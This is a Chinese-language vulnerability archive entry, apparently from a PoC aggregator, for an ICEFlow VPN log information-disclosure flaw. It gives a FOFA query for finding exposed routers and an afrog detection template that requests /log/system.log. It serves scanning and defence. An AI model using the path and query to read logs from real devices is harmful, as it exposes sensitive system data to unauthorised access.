---
title: 'iceflow-vpn-information-leakage: ICEFlow VPN 信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ICEFlow VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/iceflow-vpn-information-leakage.yaml
biupoc_url: https://poc.biu.life/ti/5-Zb6OHzLCqFxoFqBZJZ_3CWkkDbq1KF-4SwVZznxvhebW0zopKNHI_2Ds5bZYhYHj1UJ3jd18aoXPPd7srv47K-03qzoOW0EiCiuI49cy6mbRHb_cs7Lw
references:
- https://github.com/hktalent/MyDocs/blob/main/ICEFlow%20VPN%20log%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2507.html
- https://cn-sec.com/archives/1872136.html
- https://avd.aliyun.com/detail?id=AVD-2021-914143
- https://vulners.com/seebug/SSV:90548
- https://github.com/Threekiii/Awesome-POC
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ICEFlow
- https://www.saury.net/2191.html
---

# iceflow-vpn-information-leakage: ICEFlow VPN 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5-Zb6OHzLCqFxoFqBZJZ_3CWkkDbq1KF-4SwVZznxvhebW0zopKNHI_2Ds5bZYhYHj1UJ3jd18aoXPPd7srv47K-03qzoOW0EiCiuI49cy6mbRHb_cs7Lw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ICEFlow VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ICEFlow VPN 存在信息泄露漏洞，攻击者可以查看日志中的敏感数据来进一步攻击系统fofa: title="ICEFLOW VPN Router"

## PoC

```yaml
id: iceflow-vpn-information-leakage

info:
  name: ICEFlow VPN 信息泄露漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    ICEFlow VPN 存在信息泄露漏洞，攻击者可以查看日志中的敏感数据来进一步攻击系统
    fofa: title="ICEFLOW VPN Router"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ICEFlow%20VPN%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
  tags: iceflow,vpn,info-leak
  created: 2025/08/20

rules:
  r0:
    request:
      method: GET
      path: /log/system.log
    expression: response.status == 200 && response.body.bcontains(b'ICEFLOW')
expression: r0()
```

独立文件：[`pocs/2025/2025_iceflow-vpn-information-leakage-iceflow-vpn-信息泄露漏洞.yaml`](../../pocs/2025/2025_iceflow-vpn-information-leakage-iceflow-vpn-信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/iceflow-vpn-information-leakage.yaml
- https://github.com/hktalent/MyDocs/blob/main/ICEFlow%20VPN%20log%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2507.html
- https://cn-sec.com/archives/1872136.html
- https://avd.aliyun.com/detail?id=AVD-2021-914143
- https://vulners.com/seebug/SSV:90548
- https://github.com/Threekiii/Awesome-POC
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ICEFlow
- https://www.saury.net/2191.html
